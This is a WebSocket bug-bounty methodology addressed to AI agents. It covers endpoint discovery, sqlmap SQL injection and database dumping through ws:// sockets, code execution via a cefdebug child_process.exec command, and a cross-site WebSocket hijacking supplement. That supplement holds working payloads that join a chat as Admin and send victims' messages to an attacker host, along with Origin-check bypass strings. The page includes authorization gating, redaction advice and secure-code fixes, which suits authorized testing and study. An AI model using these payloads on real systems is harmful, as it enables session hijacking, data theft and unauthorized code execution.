---
technology: "WebSocket"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
layer: ws/wss endpoint attack method (protocol-common; socket.io and DevTools subprotocols included)
version: 1.3
last-refresh: "2026-12-15"
source: "corpus-mined + upstream-verified (RFC 6455 semantics, sqlmap native ws://`lib/request/websocket.py` for ws:// targets); CSWSH supplement 2026-11-19 verified against primary advisories (Schneider canonical writeup, GHSA/CVE records for PraisonAI, Next.js, Dozzle, websocket-driver); 2026-12-03 enrichment pass added triage table, scope discipline, a WebSocket-library DoS CVE table, and a coverage closeout, grounded in GHSA records for `ws` (CVE-2026-140009, CVE-2026-48779) and Engine.IO (CVE-2026-137200); supplement 2 2026-12-15: loopback CSWSH, middleware-asymmetry recon, raw Engine.IO grammar, frame races, broadcast sinks, tooling — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "chains distilled from the same gated corpus as the overview page; tool capabilities verified against project sources. CSWSH-depth supplement (2026-11-19) adds origin-validation bypass families, the PoC harness, message-level authz, and subprotocol/compression quirks, each re-verified against primary sources. Enrichment pass (2026-12-03, model claude-opus-4-8) brought the main body to the FastAPI exemplar standard: a where-the-money-is triage table, deepened phase decision points and expected outputs, VULNERABLE/SECURE pairs for the injection and configurable-auth sinks, a noise/scope-discipline section, a WebSocket-library DoS CVE quick table, and a falsifiable-claims coverage closeout — each load-bearing claim verified against primary sources (ws/Engine.IO GHSA advisories, sqlmap source `lib/request/websocket.py`). Companion page: [[websocket]]. Supplement 2 2026-12-15: aw-junaid/bug-bounty methodology deltas (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only."
---

# WebSocket — bug-bounty methodology

Companion overview: [[websocket]]. The protocol-common method: find the endpoint, learn its message grammar, then attack the handler behind it — with one browser-borne class (CSWSH) that has no HTTP equivalent.

**Audience and rules of engagement.** Bug-bounty hunters and red teamers operating under written authorization, and the AI agents that assist them. Everything below is single-request, low-volume, and evidence-oriented; the state-changing and resource-exhaustion probes are explicitly gated (see *Noise and scope discipline*). Every example uses RFC 5737 / `example.com` placeholders.

### Where the money is (triage priority)

WebSocket findings cluster into a handful of classes with very different payouts. Work them in this order on a fresh target — the first two have no clean HTTP equivalent and are where the socket surface pays, the middle band is the same bug classes the REST API has (but invisible to REST-focused reviewers and scanners), and the tail is hardening.

| Priority | Class | Where on this page | Typical shape | Typical bounty severity |
|---|---|---|---|---|
| 1 | CSWSH (cross-site WebSocket hijacking) | Phase 4, Supplement S.1–S.4, S.8b | Cookie-auth socket, no/weak `Origin` check, `SameSite` not `Strict` | High–Critical |
| 2 | Loopback DevTools / debug sockets | Phase 6 | `ws://127.0.0.1/<uuid>` CEF/Electron debugger = unauth code execution | Critical (post-foothold) |
| 3 | Injection behind the frame (SQLi, deser, cmd) | Phase 3 | JSON field → query/deserializer with no WAF, no logging | High–Critical |
| 4 | Message-level authz (BFLA/BOLA per frame) | Supplement S.5 | Role/ownership checked only at handshake, not per command frame | High |
| 5 | Handshake auth weakness | Phase 5 | Token = a cookie; configurable/repointable auth backend | High |
| 6 | SSRF-to-WebSocket (internal socket reach) | Phase 7 | Public-tier SSRF reaches an internal chat/command socket | High |
| 7 | Subprotocol / JSON-frame injection | Supplement S.6 | Unescaped field concatenated into a delimited frame | Medium–High |
| 8 | Token-in-query-string / mixed-content `ws://` | Supplement S.7 | `wss://…?token=` logged; `ws://` on an `https://` page | Low–Medium |
| 9 | Library DoS (fragment/Pong/upgrade floods) | *Verified CVE quick table* | Unpatched `ws`/Engine.IO/`websocket-driver` memory or crash DoS | Low–Medium (gated) |

Phases 1–2 build the target map (endpoint inventory + message grammar); Phases 3–7 and the CSWSH supplement are where the payouts come from. The single most productive sentence: **the handshake authenticates a connection; it never authorizes the frames that flow over it** — authentication is not authorization, and on a socket that split is the default, not the exception.

## Phase 1 — Endpoint discovery

Ws servers don't live in the web root. Find them:

- **Page source / JS bundles**: grep rendered HTML and linked scripts for `new WebSocket(`, `io("ws://`, `ws://`, `wss://`, and `Sec-WebSocket`. The constructor argument is the full inventory.
- **Minified/obfuscated client JS**: run it through a JavaScript deobfuscator (several online tools exist); the deobfuscated output yields `const socket = io("ws://support.example.com", {...})` with the auth scheme attached.
- **nmap**: non-standard high ports listed as `unknown` or plain `http` (9091, 5789, 5000-style); anything that answers `GET /` with `Failed to open a WebSocket connection: did not receive a valid HTTP request.` is a raw ws server — the banner often names the library and version (Python `websockets/10.4` style `Server:` header).
- **Proxy captures**: Burp's WebSockets history tab records live frames once the browser client connects — the fastest way to learn the event grammar.
- **Compiled clients**: desktop apps embed ws URLs; for PyInstaller binaries, extract with pyinstxtractor, decompile the `.pyc` (unpyc3 or equivalent), and read `ws_host` constants. The `/version`-style subpaths found there are the server's real API.
- **On-host enumeration after a foothold**: `ss -tulnp` — loopback ws servers (127.0.0.1:5000-style) back internal services the web tier proxies to.

The raw-server banner probe, with expected output — a one-request fingerprint that also leaks the library and version:

```bash
# a plain GET to a raw ws port: the error body names the library
curl -is http://ws.example.com:5789/ | sed -n '1,20p'
# -> HTTP/1.1 426 Upgrade Required   (or 400) with a body like:
#    "Failed to open a WebSocket connection: did not receive a valid HTTP request."
#    and often  Server: Python/3.11 websockets/12.0   <- library + version for the CVE table
```

**Decision point.** A `426`/`400` with that body on an odd port = raw `ws`/`websockets`/Node `ws` server → go to Phase 2 with a raw client. A `/socket.io/` path or an `EIO=` query in captured traffic = socket.io/Engine.IO → use the matching client and keep the polling fallback in mind. A UUID path on loopback (`/<uuid>`) = a DevTools debug socket → Phase 6, treat as code execution.

**Evidence to capture.** The constructor line from the client JS (`new WebSocket("wss://…")` / `io("wss://…", {...})`) with its auth payload, the banner response verbatim (library + version), and the full endpoint inventory as a table of `host:port/path × transport (raw ws / socket.io / debug) × auth scheme`. That table is your Phase 2–7 queue.

## Phase 2 — Learn the message grammar

Before injecting anything, capture both directions:

- **Passive**: proxy the browser session (Burp) and let the real client talk; note event names (`user_join`, `private_recv`) and JSON field names.
- **Active proxy**: point the client (or a copy of it) at a small Python proxy that prints both directions while forwarding to the real server:

```python
# ws proxy pattern: run local, repoint the client's host entry at it
python3 ws_proxy.py --host 127.0.0.1 --port 5789 --remote_url ws://198.51.100.10:5789
```

- **Minimal client** once you know the frames (the standard asyncio pattern with the `websockets` library):

```python
import asyncio, json, websockets
async def hello(msg):
    async with websockets.connect("ws://ws.example.com:5789/version") as ws:
        await ws.send(msg)
        return await ws.recv()
while True:
    print(asyncio.run(hello(json.dumps({"version": input()}))))
```

socket.io servers: connect with the socket.io JS client (or a Python socket.io client) instead of raw frames; the polling fallback (`GET /socket.io/?EIO=4&transport=polling&sid=...`) lets you speak events over plain HTTP when sockets are blocked.

The fastest grammar capture needs no code at all — read it from the browser:

```text
# Chrome DevTools: Network → click the WS request → Messages tab
#   -> every frame both directions, green ↑ = client→server, incoming = server→client,
#      with timestamps. Firefox: the Response/frames pane.
# expected: you see the live event names and JSON field names before writing a client,
#   e.g.  ↑ {"event":"user_join","username":"alice"}   ↓ {"event":"private_recv","from":...}
```

**Decision point.** Once you have the event names and field names: an id/ticket field that the server validates → Phase 3 (injection). An event that names *another user or object* (`user_join {username:"Admin"}`, `read {room:"B-private"}`) → message-level authz (Supplement S.5). A field that is echoed back into a frame → subprotocol/JSON injection (S.6).

**Evidence to capture.** The raw frames both directions for each event you will attack (request frame + the server's response frame), and the exact JSON field names. For the two-account swaps later, record the object IDs that belong to each account from these captures.

## Phase 3 — Injection behind the socket

The handler on the other end is usually an unhardened query or deserializer.

- **Blind boolean SQLi**: id/ticket-check patterns that answer only "valid/invalid". Test `OR 1=1` first through the socket; if validity flips, it's injectable.
- **Automated**: sqlmap speaks `ws://` and `wss://` URLs natively. Current sqlmap ships its own dependency-free RFC 6455 client at `lib/request/websocket.py` (the header calls it a replacement for the `websocket-client` third-party library, pure standard library, Python 2.7/3.x); `connect.py` routes any target whose URL `startswith("ws")` through it — so no extra module is needed. One caveat worth knowing: for `wss://` that client uses `ssl._create_unverified_context()`, so it will connect through a self-signed or intercepting cert without complaint (convenient for you, but it means a cert error is never the reason a run fails). Point it straight at the socket with the JSON body and a `*` marker:

```bash
sqlmap -u "ws://soc.example.com:9091" --data '{"id": "*"}' --dbs --threads 10 --level 5 --risk 3 --batch
sqlmap -u "ws://soc.example.com:9091" --data '{"id": "*"}' -D target_db --dump --batch
# expected on an injectable field: sqlmap confirms "parameter '#1*' is injectable",
#   names the technique (boolean-based blind / UNION) and the back-end DBMS, then lists DBs.
# expected on a non-injectable field: "all tested parameters do not appear to be injectable".
```

Keep `--threads` modest and prefer `--technique=B` (boolean blind) first on a socket you do not want to hammer; `--level/--risk` at 5/3 is thorough but noisy — reserve it for an endpoint you have confirmed is in scope and tolerant.

- **Manual UNION through a field**: for SQLite backends reach for `sqlite_master` — enumerate tables by `rootpage` (`" UNION SELECT name,2,3,4 FROM sqlite_master WHERE rootpage = N-- -`), pull the DDL with `sql` instead of `name`, then dump. (Dialect fingerprint: `version()`/`@@version` erroring while `sqlite_version()` returns = SQLite.)
- **Deserialization through frames**: .NET ws services that JSON-deserialize messages with `TypeNameHandling` set (Auto/AutoWithGenerics in Newtonsoft.Json) accept `$type` in the JSON — a payload naming file-reading types yields arbitrary file read; escalate from there.

The failure in code, and the fix — the point is that the frame is just another untrusted string, with none of HTTP's incidental guards in front of it:

```python
# VULNERABLE — the frame's field is concatenated into the query; no WAF, no logging on this path
async for raw in ws:
    msg = json.loads(raw)
    row = db.execute(
        f"SELECT valid FROM tickets WHERE id = '{msg['id']}'"   # id = "x' OR '1'='1" flips validity
    ).fetchone()
    await ws.send(json.dumps({"valid": bool(row)}))

# SECURE — parameterized query; the field is data, never structure
async for raw in ws:
    msg = json.loads(raw)
    row = db.execute(
        "SELECT valid FROM tickets WHERE id = ?", (msg["id"],)   # bound parameter
    ).fetchone()
    await ws.send(json.dumps({"valid": bool(row)}))
```

**Decision point.** A boolean field that flips on `' OR '1'='1` (validity changes) but not on `' OR '1'='2` = confirmed blind SQLi → automate with sqlmap or the manual UNION. A `$type`-honoring .NET service that returns file contents = insecure deserialization → report immediately, it is usually RCE-adjacent. No change on any structural payload = parameterized or not a SQL sink → pivot to the next field.

**Evidence to capture.** The exact request frame and the server's response frame for the baseline, the true payload, and the false payload — the boolean flip between them *is* the proof. For an automated dump, keep the first few rows only and redact the data; the injectability (sqlmap's "parameter is injectable" line + one proof row) is the finding, not the full table.

## Phase 4 — Origin and cross-site abuse (CSWSH)

Test whether the handshake enforces `Origin`:

1. From any other origin you control (a local HTML page is enough), open `new WebSocket("ws://target.example.com/ws/")` and include credentials (`websocket = new WebSocket(...)` from a page where the victim is logged in — cookies ride automatically for same-site cookies; use `wss://` against TLS hosts).
2. If the connection succeeds and the first message returns authenticated data, it is hijackable.

Weaponization (requires victim interaction, delivered via XSS, host-header-injection password-reset flows, or any HTML injection):

```html
<script src="http://ATTACKER_IP/socket.io.js"></script>
<script>
  var socket = io.connect("http://chat.example.com");
  socket.emit("user_join", { username: "Admin" });          // join as the victim
  socket.on("private_recv", (data) => {                     // harvest their messages
    navigator.sendBeacon("http://ATTACKER_IP/loot", JSON.stringify(data));
  });
</script>
```

Discovery order for the event names: register two of your own accounts, send a private message between them, and read the event in the proxy capture before crafting the payload.

> This phase has a full depth pass below — **Supplement S.1–S.4, S.8, S.8b**: the four-condition target profile, the eight origin-validation bypass families with their crafted `Origin` strings, the reportable PoC harness and handshake capture, the verified origin-CVE table, `websocat`/`wscat`/Burp usage with expected output, and the severity-adjudication ladder. Treat S.1–S.8b as the expanded Phase 4; the steps here are the quick form.

## Phase 5 — Handshake auth weaknesses

- Tokens attached at connect time usually come from cookies in the client (`auth: {token: getCookie("SESSION")}`) — the socket is only as strong as that cookie; steal it and you hold the socket with no second factor.
- Configurable auth backends: source review sometimes shows the auth server (LDAP URL) is a setting, not a constant — repoint it at a server you run and the app authenticates your users (run the client locally to drive it).
- No per-message auth: a join event that names another user (`user_join {username: "Admin"}`) is honored because the handler trusts the established socket. (This is the message-level authz gap — full method, two-account swap inside the frame grammar, and VULNERABLE/SECURE pair in **Supplement S.5**.)

The configurable-auth-backend failure is worth a code pair because source review is how you find it, and it is devastating when present — the app will authenticate *your* users:

```python
# VULNERABLE — the auth server is a setting, trusted as given; repoint it and you own the login
AUTH_URL = os.environ.get("AUTH_LDAP_URL", "ldap://auth.internal:389")   # attacker-influencable
async def authenticate(ws, creds):
    conn = ldap.initialize(AUTH_URL)          # whatever host the config names
    return conn.simple_bind_s(creds["user"], creds["pass"])   # "valid" per the attacker's server

# SECURE — auth backend is a pinned constant (or a validated allowlist entry), not free config
AUTH_URL = "ldaps://auth.example.com:636"     # not overridable from request-reachable config
```

**Decision point.** Token attached at connect = just a cookie (`auth:{token:getCookie("SESSION")}`) → the socket is only as strong as that cookie; a stolen cookie holds the socket with no second factor, and the CSWSH preconditions (Supplement S.1) now apply. Auth backend URL is a mutable setting → repoint a local client copy at a server you run and test whether the app authenticates it. Token sits in the query string (`?token=`) → Supplement S.7 (leakage into logs/history/`Referer`), reportable on placement alone.

**Evidence to capture.** For the cookie case: the client code line that sources the token from the cookie, plus a capture showing the socket established with only that cookie. For the configurable-backend case: the config/source line proving the backend is attacker-influencable, and a capture of your repointed client being authenticated — never ship real captured credentials; redact.

## Phase 6 — Loopback and DevTools sockets

With any shell on the host, enumerate `ss -tulnp` for loopback ws listeners:

- **CEF/Electron remote debugging**: ws URLs with UUID paths on 127.0.0.1. The cefdebug tool (built from the public research on CEF/VSCode debuggers being enabled by default) lists them and executes JavaScript in the application:

```bash
./cefdebug --url ws://127.0.0.1:24891/<uuid> \
  --code "process.mainModule.require('child_process').exec('cmd payload')"
```

That is code execution in the desktop app's context — no authentication exists on the debug socket.
- **Internal service sockets**: ws://127.0.0.1:5000-style endpoints behind web tiers speak small JSON command grammars (`{"RemoveOrder": ...}`) — replay them with the Python client from Phase 2 against the loopback address once you have a foothold.

The enumeration step, with expected output:

```bash
ss -tulnp | grep -iE '127\.0\.0\.1|::1'
# -> LISTEN 0 128 127.0.0.1:24891  ...  users:(("app",pid=...))   <- a UUID-path debug socket
#    LISTEN 0 128 127.0.0.1:5000   ...  users:(("svc",pid=...))   <- an internal command socket
# then list the debug targets without executing anything:
curl -s http://127.0.0.1:24891/json | jq '.[].webSocketDebuggerUrl'
# -> "ws://127.0.0.1:24891/devtools/page/<uuid>"   <- the console endpoint
```

**Gating.** The `cefdebug --code` form *executes code* in the application and the `{"RemoveOrder":...}` replays *change state*. Both are state-changing actions: run them only with explicit written authorization for this host, and when you must demonstrate execution, prove it with a benign marker (write a known string to a temp file, read it back) rather than anything with side effects. List and describe the socket first; execute only to the minimum needed for proof.

**Decision point / evidence.** A reachable debug socket (`/json` returns a `webSocketDebuggerUrl`) = unauthenticated code-execution primitive — capture the `/json` listing and the handshake; a single benign-marker execution is the PoC. An internal command socket = replay one read-only command first (an enumerate/list verb) and capture its response before touching any mutating verb.

## Phase 7 — SSRF-to-WebSocket

When the only path to an internal ws service is an SSRF in the public tier:

- Fetch the client source through the SSRF (download links like `/files/client_source.zip` are gold) and study it offline.
- Cross-protocol tricks let an HTTP-speaking SSRF reach a ws port; otherwise repoint a local copy of the client (hosts entry or its `ws_host` constant) at the internal address through whatever forwarding the SSRF gives you.

**Decision point / evidence.** If the SSRF can complete a ws handshake to the internal address (you see a `101` or frames come back), you have reached the internal socket — capture that handshake/first-frame as the PoC and stop; enumerating the internal command grammar is a separate, gated step. If only HTTP reaches the port, the client-source download (studied offline) plus a single internal-reach proof (one echoed internal response) is the finding; do not pivot into scanning the internal network unless the program explicitly permits it.

## Tool quick reference

- Discovery: nmap full-port plus the JS greps; Burp's WebSockets history; pyinstxtractor + a Python decompiler for packaged clients.
- Clients/proxies: the Python `websockets` library (asyncio pattern above), the `websocket` client library (`ws = websocket.WebSocket(); ws.connect("ws://...")`), socket.io JS/Python clients.
- Injection: sqlmap against `ws://` targets; hashcat/john for hashes dumped through the socket.
- Loopback abuse: cefdebug for CEF/Electron debug sockets.

## Disclosure notes

CSWSH reports must show the missing `Origin` check (a capture from an unrelated origin), not just the exploit page. SQLi-through-websocket reports should include the exact JSON frame and the boolean flip. Never ship the harvested session cookies or private messages in the write-up — redact the frames.

Structure every finding impact-first: title names the class and the concrete impact ("Unauthenticated attacker page reads any logged-in user's private messages — CSWSH on `wss://chat.example.com/ws/`"), then preconditions (what the victim/attacker needs), then copy-pasteable PoC with expected-vs-actual, then redacted evidence, then a root-cause-aware remediation pointing at the relevant VULNERABLE/SECURE pair above. Severity rules of thumb: cross-user read of private data via CSWSH — High; state change / code execution (debug socket, admin frame, BOLA write) — Critical; injection behind a frame — High–Critical; token-in-query-string or mixed-content `ws://` — Low–Medium; library DoS — Low–Medium and only where authorized.

## Noise and scope discipline

The socket surface tempts volume — it has no WAF, no logging on the message path, and automated tooling that will happily hammer it. Resist. Everything in this methodology is designed to be single-request or handful-of-requests; the few classes that are inherently abusive are called out here so you gate them explicitly rather than stumbling into an outage.

**Do NOT, at volume or without explicit written authorization:**

- **Run the library-DoS probes below as anything but a single, watched request.** A fragment flood, a Pong-buffering flood, or a decompression bomb (Supplement S.6) is a *denial-of-service* by construction. Send **one** crafted frame, watch latency/memory for a beat, stop, and report the version match — the version is the finding, not a sustained outage. Never parallelize these. Most programs treat an actual service disruption as out-of-scope even when the underlying bug is in-scope.
- **Exfiltrate the victim's data in a CSWSH PoC.** Capture *one* authenticated frame, redact it, and stop (Supplement S.2). `event.data` in the harness proves reachability, not a mandate to stream message history to your collector.
- **Execute side-effecting commands on a debug/command socket.** The `cefdebug --code` and `{"RemoveOrder":...}` forms change state; demonstrate execution with a benign marker, list-and-describe before you act (Phase 6).
- **Dump whole tables through a confirmed SQLi.** sqlmap at `--level 5 --risk 3 --threads 10` against a production socket is loud and can be destructive (stacked queries at `--risk 3`); confirm injectability with boolean-blind first, keep one proof row, and leave the full dump for a lab copy or an explicitly-permitted engagement.
- **Credential-stuff or fuzz the handshake at scale.** A handful of requests demonstrates a missing rate limit or an auth gap; a flood is abuse.

**Rule of thumb:** if a probe's *purpose* is to measure how much the server can take, it is a DoS and needs its own authorization line in the rules of engagement. If a probe's purpose is to establish a control gap (Origin accepted, frame executed, field injectable), one request proves it — send one.

## Verified CVE quick table — WebSocket libraries (current-year, DoS-class)

Fingerprint the library and version first (Phase 1 banner probe; `ws`/Engine.IO versions from the client bundle or `package.json`/lockfile when source is in scope), then match here. These are the current-year WebSocket-*library* advisories whose technique is live — all are availability-only (no data exposure), all are single-request to *demonstrate*, and all are gated by the discipline above. CVEs older than ~a year get one line of context and live in the CSWSH supplement's S.4 table (origin/CSWSH CVEs) instead.

| Library | CVE / GHSA | Mechanism (attacker view) | Affected | Fixed |
|---|---|---|---|---|
| Node `ws` | **CVE-2026-140009**, GHSA-37g9-w4hg-h9qr (CVSS 7.5, CWE-400/770) | **Unbounded automatic Pong.** Pause reads (`ws.pause()`), then flood the peer with Ping frames; the server buffers the auto-generated Pong replies without limit until OOM kills the process. Workaround upstream is `autoPong:false` + rate-limiting. | `<5.2.8`, `6.0.0–<6.2.7`, `7.0.0–<7.5.14`, `8.0.0–<8.23.0` | 5.2.8 / 6.2.7 / 7.5.14 / 8.23.0 |
| Node `ws` | **CVE-2026-48779**, GHSA-96hv-2xvq-fx4p (CVSS 7.5, CWE-400/770) | **Tiny-fragment memory exhaustion.** Many very small fragments/data chunks at modest traffic allocate per-fragment structural wrappers that far exceed the documented message-size cap → OOM. Workaround: lower `maxPayload`. | `1.1.0–<5.2.5`, `6.0.0–<6.2.4`, `7.0.0–<7.5.11`, `8.0.0–<8.21.0` | 5.2.5 / 6.2.4 / 7.5.11 / 8.21.0 |
| Engine.IO (under Socket.IO) | **CVE-2026-137200**, GHSA-v775-f652-7rv6 (CVSS 7.5, CWE-248) | **Unhandled upgrade error.** An upgrade request to a non-Engine.IO path, with the client abruptly dropping (`ECONNRESET`) before the destruction timeout, makes the socket emit an `error` event with no listener → uncaught exception → whole Node process crashes. Unauthenticated. | engine.io `<6.6.12` (Socket.IO pulls it transitively) | 6.6.12 |
| `websocket-driver` (Ruby/Node, Faye) | **CVE-2026-54464** (detailed in Supplement S.6) | **permessage-deflate size-limit bypass.** The max-message-size check runs on the *compressed* frame length, so a small compressed frame inflates past the cap — a decompression bomb; the fix moves the check to post-inflate. Sibling advisories hit `bandit`/uWebSockets with the same before-the-length-check inflate. | `<0.8.1` | 0.8.1 |

Using the table: a banner reading `websockets/12.0` (Python) or a bundle pinning `ws@8.18` tells you at a glance whether the target sits below a fix line. The report is "running `ws` 8.18.0 (`< 8.23.0`), vulnerable to CVE-2026-140009" plus the one-request latency/memory observation — not a sustained flood. Audit the *deployed* dependency, not the repo: lockfiles and container images pin stale wheels long after a manifest looks clean.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the exact frames/payloads, the result, and the boundary you did not cross so any residual-risk note stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A page on an unrelated origin can open the socket with the victim's session | foreign-`Origin` handshake is refused (403 / no `101`) on a server-owned exact-match allowlist, **and** the session cookie is `SameSite=Strict`, across every bypass family in S.3 |
| A low-privilege socket can issue a privileged or cross-object frame | every admin/foreign-object frame is re-authorized per message (S.5), not just at handshake |
| A frame field reaches an interpreter (SQL/deserializer/shell) | no field changes query structure or deserializes attacker types; boolean/true-false payloads produce identical responses (Phase 3) |
| Frames or the auth token cross a boundary an attacker can read | `wss://` on every segment observed; no token in the query string or on a cleartext `ws://` the client can be made to use (S.7) |
| A loopback debug/command socket is reachable and acts | no `webSocketDebuggerUrl` is reachable unauthenticated; internal command sockets reject replayed frames (Phase 6) |
| A single client can deny service | one crafted fragment/Pong/upgrade/deflate probe does not move memory/latency, or the library sits at/above its fix line (CVE table) |
| An internal ws service is reachable from the public tier | the SSRF cannot complete a handshake or echo an internal response (Phase 7) |

The claims you can rarely close from outside: whether `permessage-deflate` yields a *practical* compression side-channel (no measured length oracle exists for WS frames — see S.6; do not claim one without one), and plaintext-on-the-wire when TLS terminates upstream of the ws process — name that as a deployment requirement on the customer, not a property of the app.

## References

Primary sources consulted for this methodology's load-bearing claims (version gates, protocol behavior, tool capability). The CSWSH supplement keeps its own verification trail at **S.10**; this list covers the main body and the current-year library-CVE table.

- RFC 6455 — The WebSocket Protocol (handshake, §4.2 leaves client auth to the server) — https://www.rfc-editor.org/rfc/rfc6455
- RFC 7692 — Compression Extensions for WebSocket (`permessage-deflate`) — https://www.rfc-editor.org/rfc/rfc7692
- sqlmap — native, dependency-free `ws://`/`wss://` client (`lib/request/websocket.py`, "replacing the websocket-client third-party library … pure standard library"; `wss` via `ssl._create_unverified_context()`) and the `startswith("ws")` routing in `lib/request/connect.py` — https://github.com/sqlmapproject/sqlmap/blob/master/lib/request/websocket.py
- CVE-2026-140009 / GHSA-37g9-w4hg-h9qr — `ws` unbounded automatic Pong memory-exhaustion DoS (CVSS 7.5) — https://github.com/advisories/GHSA-37g9-w4hg-h9qr
- CVE-2026-48779 / GHSA-96hv-2xvq-fx4p — `ws` tiny-fragment memory-exhaustion DoS (CVSS 7.5) — https://github.com/websockets/ws/security/advisories/GHSA-96hv-2xvq-fx4p
- CVE-2026-137200 / GHSA-v775-f652-7rv6 — Engine.IO unhandled-upgrade-error uncaught-exception crash (CVSS 7.5, under Socket.IO) — https://github.com/advisories/GHSA-v775-f652-7rv6
- CWE-1385 (Missing Origin Validation in WebSockets), CWE-346, CWE-400, CWE-770, CWE-248 — https://cwe.mitre.org/
- CEF/Electron remote-debugging socket abuse (`cefdebug`) — https://github.com/taviso/cefdebug

---

## Supplement — CSWSH depth, origin-validation bypasses, and WS-layer quirks (added 2026-11-19)

*Source: Christian Schneider's canonical CSWSH writeup (2013, CWE-1385 update) and the PortSwigger/pentest-tools method; origin-bypass families and the compression/authz quirks re-verified against primary advisories (CVE-2026-55536 PraisonAI, CVE-2026-27977 Next.js, CVE-2026-44985 Dozzle, CVE-2026-54464 websocket-driver). Extends Phase 4 (CSWSH) and Phase 5 (handshake auth); nothing above was rewritten. This is the depth pass on the one WebSocket bug class with no HTTP equivalent — treat it as the expanded Phase 4.*

### S.1 — Why CSWSH is the payout class (the target profile)

Cross-Site WebSocket Hijacking is the highest-signal WebSocket finding because it inverts the thing every web developer learned from CSRF. CSRF is *write-only*: a malicious page can fire a request with the victim's cookies but cannot read the response (the Same-Origin Policy hides it). **The WebSocket handshake is not restrained by the Same-Origin Policy at all.** It is an ordinary `GET` with an `Upgrade` header; the browser attaches the victim's cookies and HTTP-auth automatically, and once the socket is open the attacker has a full *read-and-write* duplex channel into the victim's authenticated session. That is why Schneider's original framing — later formalized as **CWE-1385, "Missing Origin Validation in WebSockets"** — calls it hijacking, not forgery.

The inversion that makes it exploitable: CORS and WebSockets both carry the `Origin` header, but their **defaults are opposite**. With CORS the browser *hides* the response unless the server opts the origin in. With WebSockets the connection is *established* even when the server sends no approval header — the server has to actively read `Origin` and reject, or the handshake succeeds from anywhere. Nothing in RFC 6455 requires the server to check it; §4.2 leaves client authentication entirely to the application.

The target profile that makes a WS endpoint hijackable — all four must hold:

| Condition | How to confirm | Where it breaks |
|---|---|---|
| Auth rides on the handshake automatically | session is a **cookie** (or HTTP-auth), not a token the JS must attach | token-in-header / token-in-first-frame auth is immune — the attacker's page can't read the token |
| Cookie is sent cross-site | cookie lacks `SameSite=Strict/Lax`, **or** attacker controls a sibling subdomain of the same site (see S.3) | `SameSite=Strict` on the session cookie kills most CSWSH outright |
| Server does not validate `Origin` | replay the handshake with a foreign `Origin` and it still returns `101` | strict equality check on a server-owned allowlist |
| The socket returns or acts on authenticated data | first server→client frame carries the victim's data, or a client→server command mutates their state | a socket that authenticates *again* per message (S.5) limits impact |

The single most important consequence: **`SameSite` is a `site` control, not an `origin` control.** It is evaluated at the registrable domain (eTLD+1) level. A cookie set for `app.example.com` with `SameSite=Lax` is still attached when `evil.example.com` opens a WebSocket to `app.example.com`, because both are the same *site*. Any XSS, subdomain takeover, or attacker-hosted content on *any* `*.example.com` is therefore a CSWSH launch point against a `SameSite=Lax` session — this is exactly the Dozzle failure (S.4). Note the handshake also needs no preflight and no CSRF token: it is a "simple" cross-site navigation-class request.

### S.2 — The PoC harness

The report is the proof, and for CSWSH the proof is a page served from an origin you control that opens the socket, receives authenticated data, and exfiltrates it to your collector. The minimal, self-contained harness (host it on `http://198.51.100.10/poc.html`, send the victim the link):

```html
<!-- CSWSH PoC — demonstrates the missing Origin check, nothing more -->
<script>
  // wss:// against TLS hosts; the victim's cookies ride automatically because
  // this page is cross-origin and the handshake is not SOP-restrained.
  var ws = new WebSocket("wss://chat.example.com/ws/");
  ws.onopen = function () {
    ws.send("READY");                         // whatever frame requests history
  };
  ws.onmessage = function (event) {
    // exfil to the collector. no-cors: we only need the request to leave,
    // we never read the collector's response, so SOP on the POST is irrelevant.
    fetch("https://198.51.100.10/loot", {
      method: "POST",
      mode: "no-cors",
      body: event.data
    });
  };
  ws.onerror = function (e) { /* handshake rejected => Origin probably checked */ };
</script>
```

For socket.io targets, load the matching client and emit the discovered event instead of a raw frame (the Phase 4 `io.connect(...)` form). Two discipline points for an authorized program:

- **Prove the control gap, not the data.** The reportable fact is "a page on an unrelated origin completed the handshake and received authenticated frames." Capture *one* frame as evidence, redact its contents, and stop. Do not stream the victim's whole message history to your collector — `event.data` in the PoC is there to demonstrate reachability, not to harvest.
- **Evidence pair.** Ship (1) the raw handshake showing your foreign `Origin:` header and the server's `101 Switching Protocols`, and (2) a single redacted frame. The handshake capture is what proves the vulnerability; the exploit page alone does not (a triager needs to see the server *accepted* the origin).

The handshake capture that belongs in the report — note the attacker `Origin`, the victim `Cookie` riding along, and the server's acceptance:

```http
GET /ws/ HTTP/1.1
Host: chat.example.com
Origin: https://evil.example                       <- unrelated origin, attacker-controlled
Cookie: SESSION=<victim-session-redacted>           <- rode along automatically (cross-site)
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==

HTTP/1.1 101 Switching Protocols                    <- server ACCEPTED the foreign origin => CSWSH
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

A server that validates `Origin` answers the same request with `403 Forbidden` (or closes before `101`); that negative capture is your control case, and a report is strongest when it shows both — foreign origin rejected on the real UI's domain, accepted (or the check bypassed per S.3) on the crafted one.

### S.3 — Origin-validation bypass families

When the server *does* read `Origin`, the bug moves from "no check" to "broken check." The validation is almost always string manipulation on an attacker-supplied header, and it fails in predictable families. Probe each by replaying the handshake (Burp Repeater clone, or `websocat --origin`, S.7) with the crafted `Origin` and watching for `101`:

| Family | Crafted `Origin` against `app.example.com` | Root cause |
|---|---|---|
| **Null origin** | `Origin: null` | Sandboxed iframe (`<iframe sandbox>`), `data:`/`file:` document, or a cross-site redirect emits `Origin: null`; code that treats `null` as "same-origin / internal" or short-circuits on it accepts it. **CVE-2026-27977** (Next.js) is exactly this: `next dev` treated `Origin: null` as a bypass even with `allowedDevOrigins` set. |
| **Suffix / `endsWith`** | `https://app.example.com.evil.net` | Check is `origin.endsWith("example.com")` or a domain-suffix test; the attacker registers `…example.com.evil.net` so the allowed string sits at the end. |
| **Prefix / `startsWith`** | `https://app.example.com.evil.net` (same string, different check) or `https://app.example.com@evil.net` | Schneider's canonical bypass: embed the expected origin as a prefix. Userinfo (`@`) tricks parsers that read up to the `@`. |
